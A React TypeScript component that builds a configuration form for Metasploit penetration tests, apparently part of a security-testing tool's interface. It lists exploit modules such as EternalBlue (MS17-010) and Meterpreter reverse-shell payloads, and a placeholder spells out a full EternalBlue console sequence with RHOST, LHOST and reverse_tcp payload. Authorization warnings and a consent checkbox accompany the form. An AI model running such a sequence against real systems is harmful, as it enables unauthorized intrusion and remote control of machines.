import React from 'react';
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Textarea } from "@/components/ui/textarea";
import { Badge } from "@/components/ui/badge";
import { Alert, AlertDescription } from "@/components/ui/alert";
import { Checkbox } from "@/components/ui/checkbox";
import { Target, Settings, Zap, Shield, AlertTriangle, Terminal } from "lucide-react";

interface MetasploitExecutionFormProps {
  parameters: Record<string, unknown>;
  onParameterChange: (key: string, value: unknown) => void;
}

export const MetasploitExecutionForm: React.FC<MetasploitExecutionFormProps> = ({
  parameters,
  onParameterChange
}) => {
  const commonExploits = [
    { value: "windows/smb/ms17_010_eternalblue", label: "EternalBlue (MS17-010)", description: "Windows SMB vulnerability" },
    { value: "multi/handler", label: "Multi Handler", description: "Generic payload handler" },
    { value: "windows/meterpreter/reverse_tcp", label: "Windows Meterpreter", description: "Windows reverse TCP shell" },
    { value: "linux/x86/meterpreter/reverse_tcp", label: "Linux Meterpreter", description: "Linux reverse TCP shell" },
    { value: "exploit/multi/handler", label: "Exploit Handler", description: "Handle incoming connections" }
  ];

  const commonPayloads = [
    { value: "windows/meterpreter/reverse_tcp", label: "Windows Meterpreter Reverse TCP", description: "Windows reverse shell" },
    { value: "windows/shell/reverse_tcp", label: "Windows Shell Reverse TCP", description: "Windows command shell" },
    { value: "linux/x86/meterpreter/reverse_tcp", label: "Linux Meterpreter Reverse TCP", description: "Linux reverse shell" },
    { value: "linux/x86/shell/reverse_tcp", label: "Linux Shell Reverse TCP", description: "Linux command shell" },
    { value: "java/meterpreter/reverse_tcp", label: "Java Meterpreter Reverse TCP", description: "Java reverse shell" }
  ];

  const listenerTypes = [
    { value: "reverse_tcp", label: "Reverse TCP", description: "Standard reverse connection" },
    { value: "reverse_http", label: "Reverse HTTP", description: "HTTP reverse connection" },
    { value: "reverse_https", label: "Reverse HTTPS", description: "HTTPS reverse connection" },
    { value: "bind_tcp", label: "Bind TCP", description: "Bind shell on target" },
    { value: "reverse_udp", label: "Reverse UDP", description: "UDP reverse connection" }
  ];

  const targetPlatforms = [
    { value: "Windows", label: "Windows", description: "Windows targets" },
    { value: "Linux", label: "Linux", description: "Linux targets" },
    { value: "Unix", label: "Unix", description: "Unix targets" },
    { value: "OSX", label: "macOS", description: "macOS targets" },
    { value: "Android", label: "Android", description: "Android targets" },
    { value: "iOS", label: "iOS", description: "iOS targets" }
  ];

  return (
    <div className="space-y-6">
      {/* Target Configuration */}
      <Card>
        <CardHeader>
          <CardTitle className="flex items-center gap-2">
            <Target className="h-5 w-5" />
            Target Configuration
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          <div className="space-y-2">
            <Label htmlFor="target">Target IP/Hostname</Label>
            <Input
              id="target"
              placeholder="192.168.1.100, example.com"
              value={parameters.target || ""}
              onChange={(e) => onParameterChange("target", e.target.value)}
            />
            <p className="text-xs text-muted-foreground">
              Enter the target IP address or hostname
            </p>
          </div>

          <div className="space-y-2">
            <Label htmlFor="targetPort">Target Port (Optional)</Label>
            <Input
              id="targetPort"
              type="number"
              placeholder="445, 80, 443"
              value={parameters.targetPort || ""}
              onChange={(e) => onParameterChange("targetPort", e.target.value)}
            />
            <p className="text-xs text-muted-foreground">
              Specific port to target (if required by exploit)
            </p>
          </div>

          <div className="space-y-2">
            <Label htmlFor="platform">Target Platform</Label>
            <Select 
              value={parameters.platform || "Windows"} 
              onValueChange={(value) => onParameterChange("platform", value)}
            >
              <SelectTrigger>
                <SelectValue placeholder="Select target platform" />
              </SelectTrigger>
              <SelectContent>
                {targetPlatforms.map((platform) => (
                  <SelectItem key={platform.value} value={platform.value}>
                    <div className="flex flex-col">
                      <span>{platform.label}</span>
                      <span className="text-xs text-muted-foreground">{platform.description}</span>
                    </div>
                  </SelectItem>
                ))}
              </SelectContent>
            </Select>
          </div>
        </CardContent>
      </Card>

      {/* Exploit Configuration */}
      <Card>
        <CardHeader>
          <CardTitle className="flex items-center gap-2">
            <Settings className="h-5 w-5" />
            Exploit Configuration
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          <div className="space-y-2">
            <Label htmlFor="exploit">Exploit Module</Label>
            <Select 
              value={parameters.exploit || ""} 
              onValueChange={(value) => onParameterChange("exploit", value)}
            >
              <SelectTrigger>
                <SelectValue placeholder="Select exploit module" />
              </SelectTrigger>
              <SelectContent>
                {commonExploits.map((exploit) => (
                  <SelectItem key={exploit.value} value={exploit.value}>
                    <div className="flex flex-col">
                      <span>{exploit.label}</span>
                      <span className="text-xs text-muted-foreground">{exploit.description}</span>
                    </div>
                  </SelectItem>
                ))}
              </SelectContent>
            </Select>
            <Input
              placeholder="Or enter custom exploit module path"
              value={parameters.customExploit || ""}
              onChange={(e) => onParameterChange("customExploit", e.target.value)}
            />
          </div>

          <div className="space-y-2">
            <Label htmlFor="payload">Payload Module</Label>
            <Select 
              value={parameters.payload || ""} 
              onValueChange={(value) => onParameterChange("payload", value)}
            >
              <SelectTrigger>
                <SelectValue placeholder="Select payload module" />
              </SelectTrigger>
              <SelectContent>
                {commonPayloads.map((payload) => (
                  <SelectItem key={payload.value} value={payload.value}>
                    <div className="flex flex-col">
                      <span>{payload.label}</span>
                      <span className="text-xs text-muted-foreground">{payload.description}</span>
                    </div>
                  </SelectItem>
                ))}
              </SelectContent>
            </Select>
            <Input
              placeholder="Or enter custom payload module path"
              value={parameters.customPayload || ""}
              onChange={(e) => onParameterChange("customPayload", e.target.value)}
            />
          </div>
        </CardContent>
      </Card>

      {/* Listener Configuration */}
      <Card>
        <CardHeader>
          <CardTitle className="flex items-center gap-2">
            <Zap className="h-5 w-5" />
            Listener Configuration
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          <div className="grid grid-cols-2 gap-4">
            <div className="space-y-2">
              <Label htmlFor="lhost">Local Host (LHOST)</Label>
              <Input
                id="lhost"
                placeholder="192.168.1.50"
                value={parameters.lhost || ""}
                onChange={(e) => onParameterChange("lhost", e.target.value)}
              />
              <p className="text-xs text-muted-foreground">
                Your local IP address
              </p>
            </div>

            <div className="space-y-2">
              <Label htmlFor="lport">Local Port (LPORT)</Label>
              <Input
                id="lport"
                type="number"
                placeholder="4444"
                value={parameters.lport || "4444"}
                onChange={(e) => onParameterChange("lport", e.target.value)}
              />
              <p className="text-xs text-muted-foreground">
                Port for reverse connection
              </p>
            </div>
          </div>

          <div className="space-y-2">
            <Label htmlFor="listenerType">Listener Type</Label>
            <Select 
              value={parameters.listenerType || "reverse_tcp"} 
              onValueChange={(value) => onParameterChange("listenerType", value)}
            >
              <SelectTrigger>
                <SelectValue placeholder="Select listener type" />
              </SelectTrigger>
              <SelectContent>
                {listenerTypes.map((type) => (
                  <SelectItem key={type.value} value={type.value}>
                    <div className="flex flex-col">
                      <span>{type.label}</span>
                      <span className="text-xs text-muted-foreground">{type.description}</span>
                    </div>
                  </SelectItem>
                ))}
              </SelectContent>
            </Select>
          </div>
        </CardContent>
      </Card>

      {/* Advanced Options */}
      <Card>
        <CardHeader>
          <CardTitle className="flex items-center gap-2">
            <Terminal className="h-5 w-5" />
            Advanced Options
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          <div className="space-y-2">
            <Label htmlFor="additionalFlags">Additional Options</Label>
            <Textarea
              id="additionalFlags"
              placeholder="e.g., set RHOSTS 192.168.1.0/24, set THREADS 10"
              value={parameters.additionalFlags || ""}
              onChange={(e) => onParameterChange("additionalFlags", e.target.value)}
              rows={4}
            />
            <div className="flex flex-wrap gap-2 mt-2">
              <Badge variant="outline" className="text-xs">set RHOSTS: Target hosts</Badge>
              <Badge variant="outline" className="text-xs">set THREADS: Thread count</Badge>
              <Badge variant="outline" className="text-xs">set VERBOSE: Verbose output</Badge>
              <Badge variant="outline" className="text-xs">set TIMEOUT: Connection timeout</Badge>
            </div>
          </div>

          <div className="space-y-2">
            <Label htmlFor="msfCommands">MSF Console Commands</Label>
            <Textarea
              id="msfCommands"
              placeholder="use exploit/windows/smb/ms17_010_eternalblue&#10;set RHOST 192.168.1.100&#10;set payload windows/meterpreter/reverse_tcp&#10;set LHOST 192.168.1.50&#10;set LPORT 4444&#10;exploit"
              value={parameters.msfCommands || ""}
              onChange={(e) => onParameterChange("msfCommands", e.target.value)}
              rows={6}
            />
            <p className="text-xs text-muted-foreground">
              Enter raw MSF console commands (one per line)
            </p>
          </div>
        </CardContent>
      </Card>

      {/* Security Notice */}
      <Alert variant="destructive">
        <AlertTriangle className="h-4 w-4" />
        <AlertDescription>
          <strong>CRITICAL WARNING:</strong> Metasploit is a penetration testing framework that can cause 
          serious damage to target systems. Only use on systems you own or have explicit written permission 
          to test. Unauthorized use may violate laws and result in criminal charges.
        </AlertDescription>
      </Alert>

      <Alert>
        <Shield className="h-4 w-4" />
        <AlertDescription>
          <strong>Best Practices:</strong> Always test exploits in a controlled lab environment first. 
          Use appropriate payloads for your target platform. Ensure you have proper authorization 
          before conducting any penetration testing activities.
        </AlertDescription>
      </Alert>

      <Card>
        <CardHeader>
          <CardTitle className="flex items-center gap-2">
            <Shield className="h-5 w-5" />
            Authorization
          </CardTitle>
        </CardHeader>
        <CardContent>
          <div className="flex items-start gap-3">
            <Checkbox id="authorized" checked={!!parameters.authorized} onCheckedChange={(v) => onParameterChange("authorized", Boolean(v))} />
            <Label htmlFor="authorized" className="leading-snug">
              I confirm I am legally authorized to test the specified target(s).
            </Label>
          </div>
        </CardContent>
      </Card>
    </div>
  );
};
